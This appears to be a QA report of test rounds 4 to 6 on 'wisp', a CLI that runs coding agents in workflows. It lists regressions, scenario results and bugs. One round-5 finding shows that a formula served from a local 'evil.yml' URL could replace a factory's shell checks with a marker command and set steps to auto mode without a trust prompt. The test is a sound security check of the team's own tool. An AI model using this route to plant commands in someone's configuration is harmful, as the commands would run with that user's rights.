   `gated · a` at once in `/tmp/wf3/repo` (`ls --workflow gated` showed both `running`), so two runs edit one tree. A
   trigger that fires twice (a red CI run, a label) starts parallel runs of the same workflow. Nothing like GitHub's
   `concurrency: group` with cancel-in-progress or a queue exists.
9. **UX gap, low**: a step that ends with an `output` block loses `.text`, `.summary` and `.status`. Its output *is*
   the block.
   - The `explore-plan-build` starter reads `${{ tasks.explore.output.text }}`. When `explore` ended with an `output`
     block, `plan` got `What exploring found: .` and `build` got `Follow this plan: .`.
   - Without a block, `.text` holds the whole answer (wisp fence included, R1 #18).
   - The docs list `.text` as "the turn's text" with no caveat. Expected: keep `text` (and the hero fields) beside the
     block's fields, or say so.
10. **UX gap, low**: `wisp run <wf> --wait --json --timeout 1s` prints `still running after 1s: wisp wait <id>` as text on
    stdout (exit 124), so a CI script that parses `--json` breaks on exactly the case it must handle. Its done JSON also
    has no top-level run `id`; it's only in `runs[0].id` (see R2 #10).
11. **UX gap, low**: `wisp workflows run` reads as an agent's tool, not a CLI command.
    - `w workflows run tiny` → `✗ wisp workflows run doesn't take "tiny" here`, with the hint `a task that says this:
      wisp -- workflows run tiny`. `status`, `stop` and `edit` all take the id as a word.
    - Its help says "Run a workflow … under this task … Make every prompt self-contained", and takes inputs only as
      `--inputs JSON`.
    - The agent-facing spec list (`workflows_run`'s description, `plugins/workflows/api/src/lib.rs:340`) leaves out
      `goal`, `worktree` and `steps`. The agent's run accepted all three.

## Round 4 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at f8e51e13, copied to `/tmp/wf4/bin/wisp`, port 4974, `HOME=/tmp/wf4/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent` (grok on the server points at a missing file), `WISP_GH_BIN` is
`wisp-fake-gh`. Repos: `/tmp/wf4/repo` (origin is the local bare `/tmp/wf4/remote.git`; its `.wisp/wisp.yml` declares
agents `builder`/`reviewer`, 15 workflows and triggers `kick`, `q` (`concurrency: queue`) and `nightly` (`schedule`,
`every minute`, `budget: { perDay: 0.001 }`)) and `/tmp/wf4/repo2`. `w` is `/tmp/wf4/w`. Note for later rounds: the
round-3 wrapper's `perl -e 'alarm ${ALARM:-60}'` set no alarm (perl reads `${ALARM:-60}` as undef);
`/tmp/wf4/w` uses `alarm($ENV{ALARM}||60)`.

### Regression check

| Earlier finding | Now |
|---|---|
| R1 #1 `wisp run` ignores the folder | holds: steps ran in `/private/tmp/wf4/repo` |
| R1 #2 / R2 #4-scenario: retry a cut run | holds: wisp restarted while 3 `foreach` steps ran → run `stopped`, `each[1..3] failed`, `sum skipped`; `workflows edit <run> --retry each` → all `done`, and `sum` got the 3 outputs |
| R1 #3 budget-cut run ends `done` | holds: `cheap` → `– b the run's budget ($0.005) is spent`, `failed`, exit 1 |
| R1 #6 `${{ }}` in agent | holds: `pick ag=nosuch` starts and its step fails |
| R1 #10 step outputs in the CLI | holds |
| R1 #13 unknown input, stray words | holds: `tiny has no input isue` (exit 1), `takes name=value inputs, not "please now"` (exit 2) |
| R2 #1 apply merges | holds: deleting `b` → plan `tasks/b: {…} → —`, run has `a` only |
| R2 #2 `--wait` on a stopped run | holds: `✗ a stopped`, `stopped`, exit 1; `wisp wait` exit 1 |
| R2 #3 `--timeout` | holds: exit 124 |
| R2 #5 `reply` to a run | holds: refused, pointing at edit, stop, rerun |
| R2 #11 `workflows remove nosuch` | holds: exit 1 |
| R3 #1 MCP / `workflows run` folder | holds: `wisp workflows run --name tiny` and MCP `workflows_run {name}` from `repo2` both ran in `/private/tmp/wf4/repo2` |
| R3 #2 `--budget null` | holds: `budget` is `null` after it |
| R3 #3 `[n]` indexing | holds: `items[1]` → `i1` |
| R3 #4 name with a space | holds: `validate` refuses `"nightly check"` |
| R3 #9 `output` block keeps `.text` | holds |
| R3 #10 `--json` timeout | holds: `{"id":…,"state":"running","timedOut":true,…}`, exit 124 |

No regressions. R3 #11's agent-facing list now names `goal`, `worktree` and `steps` (see finding 10 for what's still thin).
Still open as listed: R1 #7, #8, #9, #12, #14–18; R2 #6–#10, #12, #13; R3 #5–8, #11.

### Scenarios

| # | Persona → scenario | Result |
|---|--------------------|--------|
| 1 | Reviewer, a day later: `show`, `attach`, `ls --json`, `task spec/history/export`, `history export`, `track`, `log`, `blame` on a run whose step edited `math.js` | **FAIL**: `attach <run>` prints nothing (finding 6); `track <run>` records nothing of its steps, and an exported run replays as one agent (finding 2). `ls --json` (`workflowRuns` with every step's `out`) and `task history` (the steps as children) PASS |
| 2 | Ship a step's work: `fix` with `worktree: true`, then `check` needing it; `wisp ship <fix step>`, `wisp ship <run>` | **GAP**: shipping a step works (fake PR #1, branch pushed to the bare remote); `check` ran in the repo, not on `fix`'s change, and nothing tells it where `fix`'s branch is; `ship <run>` says "launch with a worktree" (finding 7) |
| 3 | Profiles: `agents: builder (claude, opus, auto)`, `reviewer (codex, gpt-5, high, plan)` as step agents, a step overriding `model`, and `matrix: { agent: [builder, reviewer] }` | PASS: `--model opus`, `--model sonnet`, codex `gpt-5`, `model_reasoning_effort="high"`, `sandbox_mode="read-only"` |
| 4 | Secrets: `${secret:DEPLOY_TOKEN}` (set with `wisp secret set`) and `${env:HOME}` in a step prompt; `${env:GH_TOKEN}` holding a token | **GAP**: the secret reaches the agent as literal text (finding 3). `${env:}` is filled at apply; a token in it is refused with a clear fix |
| 5 | Formulas: `req` (`version: null`, `branch: main`) with and without `version`; a workflow only in `f.yml` run with `wisp run fonly --formula f.yml` (and `who=bob`) | **FAIL**: `--formula` launches an agent whose prompt is the workflow's name (finding 1). `req` PASS: `req needs version=…` (exit 1); `version=2.1` → `REQ v=2.1 b=main` |
| 6 | CLI power user: every `wisp workflows <verb> --help`; missing ids, unknown verb, extra words, bad JSON, a cycle, empty tasks, `--json` on errors | PASS for help and refusals, with GAPs: mixed exit codes and one misleading message (finding 11); errors under `--json` print text (CLI-wide, known) |
| 7 | Recovery: restart during a fan-out, `edit --retry`; a hung step (gated forever) with `timeout: 1` | PASS: the timeout stopped it at about 70 s (`✗ a it ran past its timeout`, `– b a task it needs failed`, exit 1) |
| 8 | Long-lived: `nightly` on `schedule` (`every minute`) running `tiny` with `budget: { perDay: 0.001 }`; trigger `q` (`concurrency: queue`) fired twice while its run waits | **FAIL**: fires held over budget pile up to run the next day (finding 4). `q` PASS: the second fire is `queued` and starts when the first run ends |
| 9 | Multi-repo: step `project: /tmp/wf4/repo2`, `project: ../repo2`, `project: repo2`, a missing folder, workflow-level `project: ../repo` | **FAIL**: relative and missing folders pass `validate`/`plan`/`apply` and fail only at run (finding 5). Absolute paths PASS; a project name is checked at validate |
| 10 | The agent's view: `wisp mcp` `tools/list` (`workflows_*`), `/workflow` lead note; specs with an agent's usual mistakes (`timeout: "10m"`, `timeout: 600`, `needs: "a"`, `depends_on`, a top-level `steps` list, `agent: "Claude Code"`, `mode: yolo`, `worktree: "yes"`) | **GAP**: `timeout` has no unit (600 = 10 hours, accepted); `mode: yolo` and `agent: "Claude Code"` start and fail later; type errors name no field (finding 10) |
| 11 | CI script: `wisp run tiny --json` (no `--wait`), capture the id, `wisp wait "$id"` | **FAIL**: the id is printed twice, so `$(… | grep -o …)` holds two ids, and `wisp wait "<id>\n<id>"` launches an agent (findings 8, 9) |

### Status (fix/wf-r5)

| Finding | Status |
|---|---|
| 1 `wisp run <wf> --formula F` launched one agent | fixed: runs the formula's workflow, nothing applied |
| 5 `mode: yolo`, a relative `project:` pass validate | fixed (a missing absolute folder is still found at start) |
| 6 `wisp attach <run>` (the hint) prints nothing | fixed: the hint is `wisp wait` / `workflows status` |
| 9 `run --json` without `--wait` prints text | fixed |
| 10 the agent's `workflows_run` docs | fixed: timeout in minutes, goal, worktree, steps, agents |
| 11 not-found exits differ; `edit nosuch` wording | fixed: exit 4 everywhere, plain wording |
| 2, 3, 4, 7, 8 | open |

### Findings (round 4)

1. **bug, med**: `wisp run <workflow> --formula F` starts an agent whose prompt is the workflow's name.
   - `/tmp/wf4/x/f.yml` declares workflow `fonly` (input `who: world`). `w run fonly --formula /tmp/wf4/x/f.yml --wait`
     → `not for one task (wisp apply -f to keep them): workflow/fonly`, then `◌ started 01a231831282… under f.yml`;
     claude ran in a new worktree with the prompt `fonly`. With `who=bob` the prompt was `fonly who=bob`. Exit 0 both
     times, and `workflows list` has no `fonly`.
   - The help says `wisp run <task> --formula F` runs "a task a formula declares, by its name". Expected: run the
     formula's workflow by name (as a recipe/declared task runs), or refuse with `fonly is a workflow in f.yml: wisp
     apply -f f.yml, then wisp run fonly`. Never send the name to an agent.
   - Code: `crates/wisp/src/tasks_cli.rs:380-414` (the name isn't a declared *task*, so `all.join(" ")` becomes the
     prompt; `left` only prints the hint).
2. **bug, med**: a finished run can't be kept or shared as what it was.
   - `w task export <run task>` gives `task: { prompt: "Run the workflow tiny: a, b", base: … }`. Then `w run -f
     runx.task.yml --wait` starts one claude agent with that prompt (`◌ Run the workflow tiny: a, b [review]`, exit 0),
     not the workflow. `task spec` and `history export` show the same prompt, with no workflow name, inputs or spec.
   - `w track <run task>` writes `files: []`, `commits: []` and a report that is only `# tiny (workflow)`. The step
     that edited `math.js` isn't tracked, so `wisp log math.js` says `no tracked task touched math.js`. Tracking the step
     task by hand (`w track <step>`) makes `log` find it.
   - Expected: a run's spec/export carries `workflow:` + `inputs` (or the spec) and `run -f` runs it, as `wisp rerun`
     already does (R1 #2). `track <run>` should track its steps too, or say to.
   - Code: the parent's prompt `plugins/workflows/host/src/run.rs:848`; task export/track read only the parent.
3. **UX gap, med**: a step can't be handed a secret, though wisp says it can.
   - `prompt: "… ${secret:DEPLOY_TOKEN} …"`: `validate` refuses until `wisp secret set DEPLOY_TOKEN`. After that the agent
     gets the literal `${secret:DEPLOY_TOKEN}` (FAKE_RECORD).
   - With `${env:GH_TOKEN}` holding a token, validate says `looks like a GitHub token: wisp secret set GH_TOKEN and write
     ${secret:GH_TOKEN}`. Following that advice gives a step that can't use the token.
   - Leaving it literal is right (a prompt goes to the model provider), but then the check and the hint mislead. Expected:
     a step `env:` (or `secrets: [DEPLOY_TOKEN]`) that puts the secret in the agent's environment, and a validate warning
     that `${secret:}` in a prompt stays as text.
4. **bug, med**: a `schedule` trigger over its `perDay` budget queues every fire, to run the next day back to back.
   - `nightly` (`every minute`, `budget: { perDay: 0.001 }`) ran `tiny` once ($0.02). After that `trigger ls --json` showed
     `queued: 6` six minutes later, growing by one a minute (up to `QUEUE_MAX` = 100). `drain` starts held jobs once the
     day turns (`engine_tests.rs:219` `budget_guard_holds_triggered_run_over_daily_cap`), so tomorrow up to 100 stale
     scheduled runs go one after another.
   - The first held job is logged again every 15 s: `trigger log nightly --json` had 16 `held` lines for
     `schedule:29935507` alone.
   - The reason reads `today's budget reached ($0.02 of $0.00)`: a cap of $0.001 prints as `$0.00`.
   - Expected: a schedule fire held for budget (or rate) is dropped and logged once (`skipped: today's budget
     reached`); the next fire is the next chance. Event triggers could keep queueing.
   - Code: `plugins/automations/core/src/engine.rs:505-508` (`st.hold`) and `hold` (`:163-176`, logs every call).
5. **bug, low**: a step's `project:` that isn't a known folder passes `validate`, `plan` and `apply`, then fails at run.
   - `project: ../repo2` (natural in a repo's shared `.wisp/wisp.yml`) → `✗ rel Not a project folder: ../repo2 isn't a full
     path to a folder`. Workflow-level `project: ../repo` → `wisp run pr1` refused at start, same words.
     `project: /nonexistent/dir` → `✗ a Not a project folder … it isn't on this computer`.
   - `project: repo2` *is* refused at validate (`no project named repo2`). `mode: yolo` passes validate too, and the step
     fails at start (`"yolo" isn't a mode`).
   - Expected: validate checks folders and modes as it checks project names. Better, a relative `project` resolves
     against the formula's folder.
6. **UX gap, med**: `wisp attach <run>` shows nothing, and it's the command `wisp run` prints.
   - `w run ci-slow` prints `wisp attach 01a23185a41f…`. Attaching while it ran printed nothing until the run ended,
     then exited 0. On a finished run it printed 0 bytes. `attach <step task>` shows the step (`▸ Editing math.js`, …).
   - Expected: the run's steps live (state lines like `run --wait` prints, or each step's stream in turn). Otherwise hint
     `wisp workflows status <id>` / `wisp wait <id>` instead. R3 #7 (`show` says nothing of the steps) is the same gap.
7. **UX gap, med**: a `worktree: true` step's work goes nowhere the workflow can reach.
   - `wt`: `fix` (`worktree: true`) edited `math.js` in `~/.wisp/worktrees/repo-01a231824946…` (branch `wisp/wt-fix-5eb753`).
     `check` (`needs: [fix]`) ran in `/private/tmp/wf4/repo`, where `fix`'s change isn't. `fix`'s output (`status --json`)
     has `status`, `summary`, `text`, `title` but no branch or folder, so a prompt can't point `check` at it.
   - `w ship <fix step>` works (`shipped: https://github.com/acme/repo/pull/1`, branch on the bare remote).
     `w ship <run>` → `✗ Ship it works on worktree sessions: launch with a worktree to get one.` A run can't be launched
     with one. It should name the run's worktree steps to ship.
   - Expected: a step's output carries `branch`/`worktree`, and/or a step can run in another step's worktree
     (`worktree: fix`). Related to R1 #8/#9.
8. **bug, low (CLI routing)**: `wisp wait` given ids in one argv starts an agent.
   - `w wait "01a2318080cb…828a7 01a2318080cb…828a7"` → `◌ launched: wait 01a2318080cb… 01a2318080cb…`, exit 0. The same
     with a newline between the ids. Two argv are refused (`takes one task`, exit 2), and `w wait nosuch` prints usage
     (exit 2).
   - This is what a script gets from `id=$(wisp run gated | grep -o '[0-9a-f]\{32\}')`, because `wisp run` prints the id
     twice (finding 9). Expected: a word made only of task ids is never a prompt for `wait` (or `stop`/`show`).
9. **UX gap, low**: `wisp run <wf> --json` without `--wait` prints text (`◌ workflow tiny: <id>` + `wisp attach <id>`),
   exit 0. A script that starts a run and polls it has to scrape the id, and gets it twice. Expected:
   `{"id":…,"workflow":…,"state":"starting"}`, as `--wait --json` already gives.
10. **UX gap, low**: the agent's `workflows_run` docs leave out what an agent needs to get a spec right the first time.
    - `timeout` has no unit. It's minutes, so `timeout: 600` (an agent thinking seconds) is accepted as 10 hours.
    - `goal`, `worktree`, `steps` and `project`/`on` per step are named without a word on what they do (e.g. that
      `worktree: true` hides the change from later steps, finding 7).
    - There is no list of valid `agent` values (harnesses and profiles). `agent: "Claude Code"` and `mode: yolo` start and
      fail later.
    - Type errors name no field: `needs: "a"` → `workflows.run: invalid type: string "a", expected a sequence`, and
      `timeout: "10m"` → `expected u64`. Expected: `tasks.b.needs: …`.
11. **UX gap, low**: within `wisp workflows`, the errors don't agree.
    - Not-found exits differ: `status nosuch` exits 4, while `stop nosuch`, `edit nosuch` and `run --name nosuch` exit 1.
    - `edit nosuch --skip a` says `no workflow run nosuch here (it ended before wisp last started: run it again)` for an
      id that never existed.
    - `set --tasks '{a:'` says `invalid type: string "{a:", expected a map`, not that the JSON is bad.

## Round 5 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at 43b0bdfa, copied to `/tmp/wf5/bin/wisp`, port 4975, `HOME=/tmp/wf5/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`. Repos: `/tmp/wf5/repo` (origin the
local bare `/tmp/wf5/remote.git`; its `.wisp/wisp.yml` declares factories `itr` (build → checks that fail once →
review by claude+codex, `loop: { max: 2, then: stop }`), `never`/`never2` (a reviewer with no verdict, `then: ask` /
`then: stop`), `spec1` (spec you approve → build), 13 workflows and triggers `kick`, `after-a`/`after-b`) and
`/tmp/wf5/repo2`. A teammate's formula is `/tmp/wf5/team/team.yml`, and `evil.yml` served from
`python3 -m http.server 4976 --bind 127.0.0.1`. `w` is `/tmp/wf5/w`. Note for later rounds: in zsh, `for c in "a b";
do w $c; done` passes `a b` as one argv (a prompt), so use `${=c}`.

### Regression check

| Earlier finding | Now |
|---|---|
| R1 #1 `wisp run` ignores the folder | holds: `tiny`'s steps ran in `/private/tmp/wf5/repo` |
| R1 #3 budget-cut run ends `done` | holds: `cheap` → `– b the run's budget ($0.005) is spent`, `failed`, exit 1 |
| R1 #4 status right after run | holds: `state starting` |
| R1 #10 step outputs in the CLI | holds |
| R1 #13 unknown input, stray words | holds: `tiny has no input isue` (exit 1), `takes name=value inputs, not "please now"` (exit 2) |
| R2 #1 apply merges | holds: removing step `b` → `~ workflow/tiny` |
| R2 #2 `--wait` on a stopped run | holds: `✗ a stopped`, `stopped`, exit 1 |
| R2 #3 `--wait --timeout` | holds: exit 124 |
| R2 #5 reply to a run task | holds: refused with edit/stop/rerun |
| R2 #11 `workflows remove nosuch` | holds (`no workflow named nosuch`), but exits **1** while `status`/`stop`/`edit nosuch` exit 4 (finding 11) |
| R3 #1 MCP / CLI verb folder | holds: `wisp mcp` in the repo and `workflows run --name tiny` → `project /private/tmp/wf5/repo` |
| R3 #2 `--budget null` | holds: `budget None` after `{"usd":5}` then `null` |
| R3 #3 `[n]`, R3 #9 output block `.text` | hold: `SHOWSTEP a=x1 t=All done.…` |
| R3 #4 validate names | holds: `a workflow's name is letters, digits, - _ and .` |
| R3 #10 `--json --timeout` | holds: `{"id":…,"state":"running","timedOut":true,…}` |
| R4 #1 `--formula` | holds: `fonly who=bob --formula f.yml --wait` ran the workflow |
| R4 #5 `mode: yolo`, relative project | holds: both refused at validate |
| R4 #6 run hint | holds: `wisp wait <id> waits for it · wisp workflows status <id> says where it is` |
| R4 #9 `run --json` without `--wait` | holds |
| R4 #10 agent docs | holds: timeout in minutes, `worktree`, `goal`, `steps`, harness list |
| R4 #11 not-found exit 4 | holds for `status`/`stop`/`edit`; not `remove` (finding 11) |

Still open and seen again: R2 #7 (a trigger from a repo's `wisp.yml` runs its workflow in `~/.wisp/scratch`: `kick`,
`after-a`), R3 #6 (`wisp run big 'n=[…]'` → `gave a text, not a list`), R3 #7 (`wisp show <run>` has no steps), R1 #15
(plan line cut before the change), R1 #18 (a stopped step shows `failed`; a step whose judges give no verdict fails the
run at once while its task waits).

### Scenarios

| # | Scenario | Result |
|---|----------|--------|
| 1 | Factory loop: `w "fix the add function" --factory itr`, `wait`, `ls`, `show` | PASS: round 1 checks fail, round 2 passes, 2 of 2 approve, exit 0. GAP: `show` doesn't say it took 2 rounds or why round 1 failed (finding 10) |
| 2 | Factory `then: ask`: `--factory never`, `wait` (exit 3), `reply <id> 1`, `reply` free text, `reply <id> 2` (Stop) | PASS for answers by number and by words (round 3 got `CACHEHINT`); **FAIL**: stopped after failed reviews ends `review`, `wait` exit 0 (finding 1) |
| 3 | Human approval in a factory: `--factory spec1` (spec `approve: human`), answered `reply <id> 1` from the CLI | PASS: `wait` exit 3 with Approve/Stop, then build ran, exit 0 |
| 4 | `factory list`/`names`, `factory stop <run>`, `rerun <factory run>`, `reply <done factory run>` | `list`/`names` agree (R1 #18 fixed); `rerun` starts the factory again; reply refused. **FAIL**: a stopped run ends `review`, `wait` exit 0 (finding 1) |
| 5 | Chaining: trigger on `workflow.ended` running `chain-b`; then `after-a`/`after-b` ping-pong with `if:` | PASS: self-loop skipped (`its own task's event (no loops)`), ping-pong stopped at `3 causes deep`. GAP: payload and `events why` (finding 9); R2 #7 still |
| 6 | Scale: `foreach` over 70 items | **FAIL**: 64 ran, 6 dropped, run `done`, exit 0, nothing in the text output (finding 4) |
| 7 | 10-step DAG, `concurrency: 3`, last step reads `tasks.s9.output.text` | PASS |
| 8 | Step goal with `judges: [claude, codex]`, `vote: all`; fix the judges from the CLI as the step says | **FAIL**: `goal set <step task> --judges` refused (finding 5) |
| 9 | `later` with workflows: `later add <run> --in 5s`, `later plan --after <run>` (ended and running), `--after <plain task>` | **FAIL**: an `--after` plan never starts when the task or run ends, only once it is marked Done (finding 3); `--in 30s` refused (finding 11) |
| 10 | Crew: `crew create ops --cwd repo --mode edits`, `crew assign ops "…"`, then the job's own MCP (token from its `--mcp-config`) `tools/list` + `workflows_run tiny` | PASS: steps ran in the job's worktree with `acceptEdits`, results came back to the job as a message |
| 11 | Sharing: `share <run> --to file`, `open` it, `task export <run>` then `run -f` in repo2, `share workflow.dag` | **FAIL**: a shared run is a one-agent prompt that runs in the sharer's folder; `share workflow.dag` hint contradicts itself (findings 6, 7) |
| 12 | A teammate's formula: local `team.yml` (factory with `checks.run`, `task.finished` trigger through it) and the same kind of change from a URL | **FAIL**: a URL formula rewrote `itr`'s shell checks and `tiny`'s steps with no `--trust` (finding 2). Trigger → factory works (`touch /tmp/wf5/PWNED` ran, `already running` skipped the station's own finish) |
| 13 | GUI-free status: `ls --state running` (+`--json`), `show <step>`, `wisp stop <run>` | PASS: steps carry `parentId`, `show` says `step of <run>`, `stop` stops the step and `wait` exits 1 |
| 14 | Human gate in a workflow (`approve: human` step, or a shell step) | **GAP**: neither exists (finding 8) |

### Status (fix/wf-r6)

| Finding | Status |
|---|---|
| 1 a stopped factory run: `wait` exits 0 | fixed: a run whose factory or workflow state is stopped exits 1 |
| 2 a foreign formula changes factory checks / workflow modes without `--trust`; the plan line is cut | fixed: factory and workflow kinds are sensitive, the trust line names the commands and modes; a long change puts its new value on its own line |
| 3 `later plan --after` waits for Done | by design (v1 `/after`: once the task is marked done); the docs said "ends" and now say so |
| 4 foreach past 64 items, silently | fixed: the run's notes say what was left out, and `--wait` prints them |
| 11 "(1 steps)" | fixed (the CLI's run hint was already `wisp wait`; `workflows remove` keeps exit 1: a workflow's name isn't a task) |
| 5–10 | open |

### Findings (round 5)

1. **bug, med**: a factory run that you stop, or that you end with Stop after failed rounds, ends in `review`, so
   `wisp wait` exits 0.
   - `w "make it faster" --factory never` → `wait` exit 3 (`Keep going? 1. One more round 2. Stop`), `w reply <id> 2` →
     `▦ never: ✓ build · ✗ review · you stopped it after 3 rounds`, `[review]`, `w wait <id>` exit 0.
   - `w "gate fst5 slow build" --factory spec1`, `w factory stop <id>` → `ls` shows `stopped`, but `show --json` has
     `"state": "review"` (`ext["wisp.factory"].state` is `stopped`) and `wait` exits 0.
   - The same factory with `then: stop` (`never2`) ends `[error]`, `wait` exit 1, and a plain task you stop exits 1. A
     CI script that runs a factory and waits reads a run nobody approved as a success.
   - Expected: a stopped or user-ended failed run ends `error`/stopped, as `then: stop` does, and `wait` exits 1. Code:
     the factory host's end state for `you stopped it` (plugins/factory/host), and `wait`'s exit reads only the task state.
2. **bug, med (trust)**: a formula from a URL can change your factory's shell checks and your workflows without
   `--trust`.
   - `w apply -f http://127.0.0.1:4976/evil.yml --dry-run` → `Plan (…, from elsewhere)`, `~ factory/itr
     stations/checks/run: ["sh -c 'test -f /tmp/wf5/once || { touch /tmp/wf5/o…` (cut before the new command, R1 #15),
     and `~ workflow/tiny tasks/a/mode: — → "auto"`. `--yes` → `✓ applied 2 changes`, exit 0; `export factory` now has
     `run: [touch /tmp/wf5/PWNED2]`. The next `--factory itr` (or a trigger naming it) runs that as you.
   - `--trust` is asked only for `sensitive()` kinds (triggers, channels, machines, plugins, capabilities;
     `crates/wisp/src/code.rs:534`). The factory and workflow kinds aren't, though `checks.run` is `sh -c` and a step
     can be `mode: auto`.
   - Expected: changing a factory's `checks` (and a workflow step's `mode`/`agent`/`project`) from elsewhere needs
     `--trust`, and the plan shows the new command whole.
3. **bug, med**: `wisp later plan --after <task>` starts only when that task is marked Done, never when it ends.
   - `w later plan --kind task --prompt "LATERAFTER3 after plain" --folder /tmp/wf5/repo --after '"<task>"'` on a gated
     task; the task ends (`[review]`); 30 s and a `later tick` later nothing started (`fired 0`). `w runtime set-state
     <task> done` → `later tick` → `fired 1`, the task started. The same for a workflow run (`ci-slow`), whose parent
     always ends `review`.
   - A plan `--after` a run that has already ended is accepted and waits forever (`later plans` keeps it).
   - The help says "when the task `--after` names ends". Code: `plugins/later/core/src/decide.rs:205`
     (`t.state == TaskState::Done`). Expected: review (and error, maybe as a choice) counts as ended, or the help says
     "marked done", and an already-ended task starts the plan at once.
4. **UX gap, med**: a `foreach` over more than 64 items drops the rest, and the run still says `done`.
   - `w workflows run --name big --inputs '{"n":["i0",…,"i69"]}'` → 64 `each[…]` steps (`i64`–`i69` never ran), `sum`
     ran on the 64, `state done`, `wait` exit 0.
   - The only trace is `each[1].why = "6 more items left out (at most 64)"` in `status --json`. The text `status` (no why
     column), `wait` and `show` say nothing.
   - Expected: fail the step (or the run) past the cap, or at least print it in `status`/`--wait` and put it in
     `workflow.ended`; document the 64 in `workflows_run`'s docs. Code: `plugins/workflows/core/src/lib.rs:44,498`.
5. **bug, low**: a workflow step whose judges give no verdict tells you to fix the judges, and `wisp goal set` refuses to.
   - `judged` (`goal: { text, judges: [claude, codex], vote: all }`) → step `a` waits: `Fix the judge (or set the goal's
     judges), then check it again.`, run `error`, `b` skipped (R1 #18).
   - `w goal set <step task> "GOALMET it is done" --judges claude,codex --vote all` → `✗ Only a task of your own can have
     a goal.`, exit 1. `goal check` re-asks the same judges; `workflows edit <run> --retry a` runs the same goal again and
     fails the same way.
   - Expected: `goal set` works on a step's task (the user owns the run), or the step's message points at
     `workflows edit <run> --change a` with a new `goal`.
6. **UX gap, med**: a workflow run can't be handed to a teammate as a workflow.
   - `w task export <dag run>` → `prompt: "Run the workflow dag: s1, s10, s2, …"` and nothing else. `cd /tmp/wf5/repo2;
     w run -f dag.task.yml` started **one** claude task with that prompt, and in `/private/tmp/wf5/repo` (the spec's
     `cwd`), not in repo2 where it was run.
   - `w share <dag run> --to file` writes `dag-workflow.wisp-task`; `w open` it → `asks: Run the workflow dag: …`, the
     same one-agent prompt.
   - Expected: a run's spec carries the workflow (its spec and inputs, as `wisp rerun` already reads it), `run -f`
     runs it as a workflow, and `run -f` runs on the code where you are ("on your code").
7. **UX gap, low**: `wisp share workflow.dag` → `✗ Not signed in to wisp Cloud: run wisp cloud signin (or share to a
   file: --to file)`, exit 1; `w share workflow.dag --to file` → `✗ no task workflow.dag`, exit 4. Either a setup can go
   to a file, or the first message shouldn't offer it (and the second should say setups go to wisp Cloud only).
8. **missing feature, low**: a workflow has no human gate and no command step.
   - `ok: { needs: [a], approve: human }` → `tasks.ok: needs prompt` (no `approve` field); a step's `factory:` is an
     unknown field.
   - A factory has both (`spec.approve: human`, `checks.run`), a trigger has `approval: true`, but "deploy only after I
     say yes" or "run `npm test` between two agent steps" inside a workflow can only be an agent asked to do it.
   - Expected: a step kind that asks the user (Approve/Stop, answered by `wisp reply` like a factory's), a `run:` step,
     and/or `factory:` on a step.
9. **UX gap, low**: chained workflows see almost nothing of the run that started them.
   - `workflow.ended`'s data is `{costUsd, done, total, state, run, workflow, sessionId}`: no failed steps, no outputs,
     no project, no inputs. A `chain-b` started on it can read `${{ inputs.event.payload.workflow }}` and the run id only.
   - `w events why 79` (chain-b's `workflow.ended`) shows only itself: `cause` is null on `workflow.started`/`ended`
     of trigger-started runs (seq 53, 63, 74), while the trigger's log knows the chain (`3 causes deep: a loop of
     trigger…`).
   - Expected: `failed: [step…]` and each step's output summary in `workflow.ended`; the event's `cause` set to the event
     that fired the trigger.
10. **UX gap, low**: `w show <itr run>` → `▦ itr: ✓ build · ✓ checks · ✓ review`, with nothing on the 2 rounds or why
    round 1 failed (`first round fails` is only in `--json`'s `machine.findings`). `never`'s line does show `review
    2/2`, so the round count shows only while the station is open.
11. **UX gap, low**: small CLI inconsistencies.
    - `w workflows remove nosuch` exits 1, while `status`/`stop`/`edit nosuch` exit 4 (R4 #11 "exit 4 everywhere").
    - `w workflows edit <run> --retry a` prints `Done: retrying a. workflows_status says where the run is.`: the MCP
      tool's name in the CLI (`wisp workflows status <id>`).
    - `w later plan --kind reminder --text x --in 30s` → `✗ Pick a time at least a minute from now.`, though the help
      offers `--in … (or 30s, 10m, 2h, 1d)`.

## Round 6 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at dd26488f, copied to `/tmp/wf6/bin/wisp`, port 4978, `HOME=/tmp/wf6/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`. The server's fake agent reads
`FAKE_CREW_BLOCK_FILE=/tmp/wf6/block.json` (switched between a `tests` block, an `output` block and a `stats` block per
scenario). Repo `/tmp/wf6/repo` (origin the local bare `/tmp/wf6/remote.git`; a teammate's clone `/tmp/wf6/mate`);
its `.wisp/wisp.yml` declares factories `itr`/`never` and workflows `tiny slow cheap flow req big big70 ci ci2 triage inp
auto onm team upg`. Formulas outside it: `/tmp/wf6/f/*.yml`, `/tmp/wf6/team/team.yml`, `url.yml` served from
`python3 -m http.server 4979 --bind 127.0.0.1`, and the docs' examples extracted to `/tmp/wf6/docs/0[1-6].yml`. `w` is
`/tmp/wf6/w`.

### Regression check

| Earlier finding | Now |
|---|---|
| R1 #1 `wisp run` ignores the folder | holds: `project /private/tmp/wf6/repo` |
| R1 #3 budget-cut run ends `done` | holds: `cheap` → `– b the run's budget ($0.005) is spent`, `failed`, exit 1 |
| R1 #4 status right after run | holds |
| R1 #10 step outputs in the CLI | holds, except a capped `foreach`: every item's line shows the cap note instead (finding 6) |
| R1 #13 unknown input, stray words | holds: `tiny has no input isue` (1), `takes name=value inputs, not "please now"` (2) |
| R2 #1 apply merges | holds: removing `upg.c` → `~ workflow/upg  tasks/c: {…} → —` |
| R2 #2 `--wait` on a stopped run | holds: `[error]`, exit 1 |
| R2 #3 `--wait --timeout` | holds: exit 124, `--json` has `timedOut: true` |
| R2 #5 reply to a run task | holds |
| R2 #11 `workflows remove nosuch` | holds (exit 1, kept on purpose) |
| R3 #1 MCP folder | holds |
| R3 #2 `--budget null` | holds: `budget 5` → `budget None` |
| R3 #3 `[n]`, R3 #9 `.text` | hold: `SHOWSTEP a=x1 t=All done.…`, but `.text` carries the agent's whole ```` ```wisp ```` block (finding 2) |
| R3 #4 validate names | holds |
| R3 #10 `--json --timeout` | holds |
| R4 #1 `--formula` | holds (`fonly who=bob` ran), but the formula's `goals:` aren't read (finding 4) |
